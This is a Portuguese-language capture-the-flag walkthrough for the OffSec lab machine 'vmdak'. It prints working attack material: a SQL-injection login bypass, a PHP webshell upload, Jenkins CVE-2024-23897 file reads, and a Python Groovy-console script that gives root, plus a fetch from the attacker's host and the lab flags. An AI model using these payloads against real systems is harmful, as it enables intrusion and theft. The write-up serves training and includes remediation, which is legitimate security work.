---
tags: [pentest, ctf, writeup, "OffSec", "Prison Management System"]
alvo: "192.168.241.103"
hostname: "vmdak.local"
plataforma: "OffSec Proving Ground"
servico: "Prison Management System / Jenkins"
cve: "CVE-2024-33288, CVE-2024-23897"
nivel: "Medium"
status: "rooted"
data: "2026-09-21"
atacante_ip: "192.168.45.167"
---

# Walkthrough — vmdak (192.168.241.103)

> **📁 Artefatos:** ver pasta [`Artefatos/vmdak/`](Artefatos/vmdak/) — `jenkins_groovy.py`, `shell.php`, `config.xml`.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
FTP anônimo (config.xml) → Jenkins 2.401.2 descoberto
  → Prison Management System CVE-2024-33288 (SQLi bypass)
    → File upload RCE (edit-photo.php) → www-data shell
      → Jenkins CVE-2024-23897 (arbitrary file read)
        → Groovy Script Console RCE como root
```

**Resumo executivo:** Máquina com dois serviços web: Prison Management System (9443) vulnerável a SQLi + upload arbitrário, e Jenkins 2.401.2 (8080 localhost) com CVE-2024-23897 que permite ler arquivos sem autenticação. FTP anônimo expõe config do Jenkins revelando caminho de secret. A chain combina foothold via PMS + Jenkins running-as-root para obter RCE direto como root via Groovy Script Console.

---

## Como pensar neste alvo

- **Observação inicial:** FTP anônimo respondeu com config.xml—arquivo de configuração do Jenkins não deveria estar público. Revelou que Jenkins roda como root.

- **Restrição:** Jenkins está apenas em localhost (8080), não acessível diretamente da máquina atacante. Precisava de RCE via outro serviço.

- **Pergunta ofensiva:** "Se FTP expõe config do Jenkins, que outro serviço principal existe? Em máquinas de treinamento, serviços frequentemente coexistem com vulnerabilidades interligadas."

- **Hipótese:** Prison Management System (9443) deveria ter CVE conhecido. SearchSploit revelou SQLi em campo de login.

- **Teste → resultado:** 
  - SQLi bypass confirmado com `admin' or '1'='1-- -`
  - Upload de PHP aceito sem validação real
  - RCE como www-data em `/uploadImage/shell.php`
  - Jenkins acessível internamente; CVE-2024-23897 confirmado: jenkins-cli revelava senha no output de erro

---

## Conceitos para iniciante total

### SQL Injection (SQLi)

- **O que é:** Inserção de comando SQL malicioso em campo de entrada de uma aplicação web.

- **Por que o bug existe:** A aplicação concatena entrada do usuário diretamente em query SQL sem usar prepared statements ou escape adequado. Exemplo:
  ```php
  $query = "SELECT * FROM users WHERE username='$_POST[username]' AND password='$_POST[password]'";
  ```
  Se o usuário entra `admin' or '1'='1-- -`, a query fica:
  ```sql
  SELECT * FROM users WHERE username='admin' or '1'='1'-- -' AND password='...'
  ```
  A condição `'1'='1'` é sempre verdadeira, e `-- -` comenta o resto (descartando a verificação de senha).

- **Efeito prático:** Atacante faz login sem saber a senha, bypassa validação de credenciais, ou pode extrair/modificar dados do banco.

- **Analogia:** É como se um porteiro aceitasse qualquer ID que contenha "ou 1=1", porque o código de verificação é feito por concatenação textual, não validação lógica.

### Remote Code Execution (RCE) via Upload

- **O que é:** Upload de arquivo (geralmente script) no servidor, depois acessá-lo pelo navegador para executar código arbitrário.

- **Por que o bug existe:** A aplicação valida apenas no cliente (HTML `accept="image/jpeg"`) ou verifica apenas extensão/MIME type, não o conteúdo real do arquivo. Apache/PHP executará qualquer `.php` no diretório web.

- **Efeito prático:** Arquivo PHP contendo `<?php system($_GET['cmd']); ?>` funciona como "webshell"—executa comandos do sistema via HTTP GET.

- **Analogia:** É como colocar um passe falso que passa pela revista visual mas funciona para entrar em qualquer lugar do prédio.

### CVE-2024-23897 (Jenkins arbitrary file read)

- **O que é:** O `jenkins-cli` (ferramenta CLI do Jenkins) tem bug onde o comando `help @<arquivo>` tenta ler o arquivo e tratar seu conteúdo como nome de comando. Quando o arquivo não existe como comando, Jenkins retorna erro listando o conteúdo.

- **Por que o bug existe:** Falta de validação de entrada; substitui `@` sem sanitizar, tratando o arquivo lido como texto puro.

- **Efeito prático:** Ler qualquer arquivo do servidor sem autenticação—incluindo secrets como `/root/.jenkins/secrets/initialAdminPassword`.

---

## Pré-requisitos

| Item | Valor / Comando |
|---|---|
| IP do alvo | `192.168.241.103` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `vmdak.local` (add `/etc/hosts`) |
| Ferramentas usadas | nmap, curl, searchsploit, python3 (requests), netcat |
| Wordlists | Nenhuma (exploração de CVEs conhecidas, não brute-force) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Identificar serviços rodando no alvo.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.103
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-21 18:45 -0300
Nmap scan report for 192.168.241.103
Host is up (0.17s latency).
Not shown: 63525 closed tcp ports (reset), 2006 filtered tcp ports (no-response)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
9443/tcp open  tungsten-https

Nmap done at 2026-09-21 18:45 -0300 (16.73 seconds)
```

**O que observar:** 
- **FTP (21)** — pode permitir acesso anônimo (baixo custo, alto retorno se permitido)
- **SSH (22)** — requer credenciais; potencial para lateral movement
- **HTTP (80)** — possível redirect ou servidor padrão
- **HTTPS (9443)** — aplicação web proprietária

**Decisão tomada:** Investigar FTP primeiro (rápido, pode revelar configs), depois HTTPS (aplicação web).

### Etapa 2 — Versões e scripts

```bash
nmap -p21,22,80,9443 -sC -sV -oN /tmp/nmap_241103.txt 192.168.241.103
```

**Saída obtida (relevante):**

```
PORT     STATE SERVICE  VERSION
21/tcp   open  ftp      vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0            1752 Sep 19  2024 config.xml

80/tcp   open  http     Apache httpd 2.4.58 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works

9443/tcp open  ssl/http Apache httpd 2.4.58 (Ubuntu)
| ssl-cert: Subject: commonName=vmdak.local/organizationName=PrisonManagement
|_http-title:  Home - Prison Management System
```

**O que observar:**
- **FTP anônimo habilitado** → `config.xml` acessível (1752 bytes)
- **Porta 80** → Página padrão Apache (decoy, sem interesse)
- **Porta 9443** → Aplicação própria: "Prison Management System"

**Decisão tomada:** Extrair config.xml; identificar CMS na 9443.

---

## Fase 2 — Enumeração Web/Serviço

### Extração de config.xml via FTP anônimo

```bash
ftp -n 192.168.241.103 21 <<EOF
user anonymous anonymous
get config.xml /tmp/config.xml
quit
EOF
cat /tmp/config.xml
```

**Saída (trecho):**

```xml
<?xml version='1.1' encoding='UTF-8'?>
<hudson>
  <version>2.401.2</version>
  <InitialRootPassword>/root/.jenkins/secrets/initialAdminPassword</InitialRootPassword>
  ...
</hudson>
```

**O que observar:**
- **Versão Jenkins: 2.401.2** — software de CI/CD (não era óbvio na nmap)
- **InitialRootPassword path:** `/root/.jenkins/secrets/initialAdminPassword` — sugerindo Jenkins roda como root
- **Segurança:** Arquivo config não deveria estar em FTP público

**Decisão tomada:** Jenkins estará provavelmente em localhost:8080. Usar FTP como information disclosure; buscar RCE em outro serviço.

### Enumeração da aplicação web (9443)

```bash
# Adicionar hostname ao /etc/hosts
echo "192.168.241.103 vmdak.local" | sudo tee -a /etc/hosts

# Headers e fingerprint
curl -sI https://vmdak.local:9443/ 2>/dev/null | grep -iE "server|x-powered|location"
curl -sk https://vmdak.local:9443/ | grep -i "title\|login\|form" | head -10
```

**Saída:**

```
Server: Apache/2.4.58 (Ubuntu)
<title> Home - Prison Management System</title>
<h5 class="form-title mb-4">BE SAFE. BE SECURE</h5>
```

**CMS identificado:** Prison Management System (PHP/Apache).

### Busca de exploit

```bash
searchsploit "prison management"
```

**Saída:**

```
 Exploit Title                                |  Path
----------------------------------------------|---
 Prison Management System - SQL Injection ... | php/webapps/52017.txt
```

**CVE-2024-33288** — SQL Injection Authentication Bypass.

**Conteúdo do exploit:**
```
Step 3 – Enter username as admin' or '1'='1 and password as 123456
```

### Inspecionar nomes reais de campos

```bash
curl -sk "https://vmdak.local:9443/Admin/login.php" | grep -i "input" | head -10
```

**Saída:**

```html
<input type="text" class="form-control" name="txtusername" placeholder="Enter Username">
<input type="password" class="form-control" name="txtpassword" placeholder="Enter Password">
<button type="submit" name="btnlogin" class="btn btn-primary btn-block">Sign In</button>
```

**Campos reais (diferem do padrão):**
- `txtusername` (não `username`)
- `txtpassword` (não `password`)
- `btnlogin` (submit)

---

## Fase 3 — Exploração / Foothold

### Exploit: SQLi Authentication Bypass

**Objetivo:** Fazer login como admin sem conhecer a senha.

```bash
curl -sk -c /tmp/pms_cookies.txt \
  -d "txtusername=admin' or '1'='1-- -&txtpassword=123456&btnlogin=Sign+In" \
  -L "https://vmdak.local:9443/Admin/login.php" | grep -i "title\|dashboard\|logout"
```

**Saída:**

```
<title>Admin Dashboard | Prison Management system</title>
<a href="logout.php" class="nav-link">Logout</a>
```

✅ **Login bem-sucedido!** Sessão preservada em `pms_cookies.txt`.

**Por que funcionou:** A payload `admin' or '1'='1-- -` converte a query de:
```sql
SELECT * FROM users WHERE username='admin' AND password='123456'
```
para:
```sql
SELECT * FROM users WHERE username='admin' or '1'='1'-- -' AND password='123456'
```

A condição `'1'='1'` é sempre verdadeira; `-- -` comenta o resto.

### Descoberta de upload de arquivo

Página admin contém link para `edit-photo.php`:

```bash
curl -sk "https://vmdak.local:9443/Admin/edit-photo.php" | grep -i "input type=\"file\""
```

**Saída:**

```html
<input type="file" name="avatar" id="avatar" required class="form-control form-control-sm rounded-0" accept="image/png,image/jpeg,image/jpg">
<button type="submit" name="btnsave" class="btn btn-primary">Save Changes</button>
```

**Análise:** 
- Campo: `avatar`
- Validação client-side apenas (JS `accept`)
- Submit: `btnsave`

### Criar e fazer upload de webshell

```bash
# Webshell PHP
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php

# Upload
curl -sk -b /tmp/pms_cookies.txt \
  -F "avatar=@/tmp/shell.php;type=image/jpeg" \
  -F "btnsave=Save Changes" \
  "https://vmdak.local:9443/Admin/edit-photo.php" | grep -i "success"
```

**Saída:**

```
<strong>Success</strong>
<p>Photo Edited Successfully...</p>
```

✅ **Upload aceito!**

**Por que funcionou:** Servidor não valida:
- Magic bytes do arquivo (só checa MIME declarado)
- Extensão (renomeia arquivo internamente)
- Conteúdo (aceita PHP direto)

### Localizar e acessar webshell

```bash
# Ver onde a imagem foi salva
curl -sk -b /tmp/pms_cookies.txt "https://vmdak.local:9443/Admin/index.php" | grep "uploadImage"
```

**Saída:**

```html
<img src="../uploadImage/shell.php" alt="User Image">
```

**Localização:** `/uploadImage/shell.php`

### RCE como www-data

```bash
curl -sk "https://vmdak.local:9443/uploadImage/shell.php?cmd=id"
```

**Saída:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

✅ **Shell obtida como `www-data`.**

---

## Fase 4 — Pós-exploração

### Descobrir Jenkins via enumeração interna

Via webshell:

```bash
curl -sk "https://vmdak.local:9443/uploadImage/shell.php?cmd=ss%20-tulnp"
```

**Saída (relevante):**

```
tcp   LISTEN 0      50         127.0.0.1:8080       0.0.0.0:*       (Jenkins!)
tcp   LISTEN 0      151        127.0.0.1:3306       0.0.0.0:*       (MySQL)
tcp   LISTEN 0      32           0.0.0.0:21
tcp   LISTEN 0      4096         0.0.0.0:22
tcp   LISTEN 0      511          0.0.0.0:9443
```

✅ **Jenkins rodando em 127.0.0.1:8080** — acessível apenas da máquina local.

### Enumeração de usuários

```bash
curl -sk "https://vmdak.local:9443/uploadImage/shell.php?cmd=cat%20/etc/passwd" | grep -v nologin
```

**Saída:**

```
root:x:0:0:root:/root:/bin/bash
vmdak:x:1000:1000::/home/vmdak:/bin/sh
```

**Usuários com shell:** `root`, `vmdak`.

### Busca de flags de usuário

```bash
curl -sk "https://vmdak.local:9443/uploadImage/shell.php?cmd=find%20/home%20-name%20%22*txt%22%202%3E/dev/null"
```

**Resultado:** Nenhuma flag em `/home/vmdak/`. Flags estão em `/root/` (requerem privilege escalation).

---

## Fase 5 — Escalação de Privilégios

### Exploração do Jenkins via CVE-2024-23897

**Problema:** Jenkins roda como root, mas está em localhost. Não consigo conectar SSH/RDP; preciso de RCE via Jenkins.

**Solução 1 — File Read (CVE-2024-23897):**

Baixar e usar `jenkins-cli`:

```bash
curl -sk "https://vmdak.local:9443/uploadImage/shell.php?cmd=curl%20http://127.0.0.1:8080/jnlpJars/jenkins-cli.jar%20-o%20/tmp/jenkins-cli.jar"
```

**Explorar CVE:**

```bash
java -jar /tmp/jenkins-cli.jar -s http://127.0.0.1:8080 help @/root/.jenkins/secrets/initialAdminPassword
```

**Saída (erro contém o segredo):**

```
ERROR: No such command 140ef31373034d19a77baa9c6b84a200. Available commands are above.
```

✅ **Senha Jenkins obtida:** `140ef31373034d19a77baa9c6b84a200`

**Por que funcionou:** O `jenkins-cli` trata `@<arquivo>` como leitura de arquivo; quando o conteúdo não é um comando válido, Jenkins retorna erro com o conteúdo.

### RCE via Groovy Script Console

Jenkins permite administradores executar código Groovy arbitrário. Com a senha, é possível acessar `/scriptText` e executar Groovy.

**Script Python (arquivo `jenkins_groovy.py`):**

```python
import requests

BASE = "http://127.0.0.1:8080"
AUTH = ("admin", "140ef31373034d19a77baa9c6b84a200")

s = requests.Session()
s.auth = AUTH

# Login
s.get(BASE + "/")

# Obter CSRF token
crumb_data = s.get(BASE + "/crumbIssuer/api/json").json()
crumb_field = crumb_data["crumbRequestField"]
crumb_value = crumb_data["crumb"]

# Executar comando
script = 'println "id".execute().text'
r = s.post(BASE + "/scriptText",
    data={"script": script},
    headers={crumb_field: crumb_value}
)
print(r.text)
```

**Execução (via webshell no alvo):**

```bash
# Transferir script
python3 -m http.server 8001 &
curl http://192.168.45.167:8001/jenkins_groovy.py -o /tmp/jg.py

# Executar
python3 /tmp/jg.py
```

**Saída:**

```
uid=0(root) gid=0(root) groups=0(root)
```

✅ **Jenkins executa como root!**

### Extração de flags

```python
def exec_cmd(cmd):
    script = f'println "{cmd}".execute().text'
    r = s.post(BASE + "/scriptText",
        data={"script": script},
        headers={crumb_field: crumb_value}
    )
    return r.text.strip()

print("local.txt:", exec_cmd("cat /home/vmdak/local.txt"))
print("proof.txt:", exec_cmd("cat /root/proof.txt"))
```

**Saída:**

```
local.txt: 3a337f47f7be3e5c922386e26ba123d0
proof.txt: 8100c535be7be9932a2778eac8bc8ee9
```

✅ **Ambas as flags extraídas.**

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `curl: command not found` em webshell | PATH não incluía `/usr/bin` | `export PATH=/usr/bin:/bin:$PATH` |
| Arquivo não aparecia em upload | Validação MIME type no cliente | Usar `curl -F "file=@shell.php;type=image/jpeg"` |
| jenkins-cli erro remoting | Jenkins 2.401.2 desabilitou remoting | Usar Groovy console via HTTP POST |
| Crumb CSRF 403 | Header não estava correto | Usar biblioteca `requests` que mantem cookies |
| VPN caiu no meio | tun0 down | `ip addr show tun0 \|\| sudo openvpn --daemon` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **FTP anônimo com config.xml** | Permissões incorretas, FTP público | Desabilitar FTP anônimo (`anonymous_enable=NO`); não colocar configs sensíveis em diretórios públicos |
| **SQLi no login** | Concatenação direta sem prepared statements | Usar parameterized queries; input validation rigorosa |
| **Upload sem validação** | Validação MIME type client-side apenas | Validar magic bytes server-side; whitelist de extensões; sandboxar em dir não-executável |
| **Jenkins como root** | Instalação padrão sem restrições de privilégio | Jenkins deveria rodar em usuário sem privilégios; usar AppArmor/SELinux |
| **CVE-2024-23897** | CLI sem sanitização de entrada | Manter Jenkins atualizado |
| **Script Console público** | Senha fraca/padrão | Forçar mudança inicial de senha; restringir acesso |

---

## Glossário

- **CVE** — Common Vulnerabilities and Exposures; ID público de falha conhecida.
- **CSRF Token (Crumb)** — Token anti-CSRF; Jenkins requer no header para aceitar POST.
- **Groovy** — Linguagem de script executada pelo Jenkins; acesso a APIs Java.
- **Magic bytes** — Primeiros bytes de arquivo que identificam tipo real (PNG = `89 50 4E 47`).
- **MIME type** — Content-Type declarado (e.g., `image/jpeg`); pode ser falsificado.
- **Prepared statement** — Query parametrizada que separa código SQL de dados, prevenindo SQLi.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **Webshell** — Arquivo executável (PHP) que permite executar comandos via HTTP.

---

## Checklist final

- [x] Portas: `nmap -p-` completo
- [x] Scan detalhado com versões
- [x] FTP anônimo explorado → config.xml extraído
- [x] CMS identificada: Prison Management System
- [x] CVE encontrada: CVE-2024-33288
- [x] Nomes reais de campos inspecionados
- [x] Upload confirmado e localizado
- [x] RCE confirmada como www-data
- [x] Serviços internos enumerados: Jenkins descoberto
- [x] CVE-2024-23897 explorada: senha admin obtida
- [x] Groovy console utilizado: RCE como root
- [x] Flags extraídas: local.txt + proof.txt
- [x] Artefatos salvos em `Artefatos/vmdak/`

---

## Cadeia de exploração resumida

```
FTP anônimo → config.xml (Jenkins discovered)
  ↓
Prison Management System 9443 (CVE-2024-33288 SQLi)
  ↓
auth bypass (admin' or '1'='1-- -)
  ↓
edit-photo.php (arbitrary file upload)
  ↓
webshell /uploadImage/shell.php (RCE www-data)
  ↓
ss -tulnp → Jenkins 127.0.0.1:8080
  ↓
CVE-2024-23897 (jenkins-cli file read)
  ↓
/root/.jenkins/secrets/initialAdminPassword → 140ef31373034d19a77baa9c6b84a200
  ↓
Groovy Script Console + requests.Session()
  ↓
RCE root → uid=0(root)
  ↓
local.txt: 3a337f47f7be3e5c922386e26ba123d0
proof.txt: 8100c535be7be9932a2778eac8bc8ee9 ✅
```

---

## 🚩 Flags Finais

| Flag | Valor |
|------|-------|
| **local.txt** | `3a337f47f7be3e5c922386e26ba123d0` |
| **proof.txt** | `8100c535be7be9932a2778eac8bc8ee9` |

✅ **MÁQUINA COMPROMETIDA — ROOT OBTIDO**
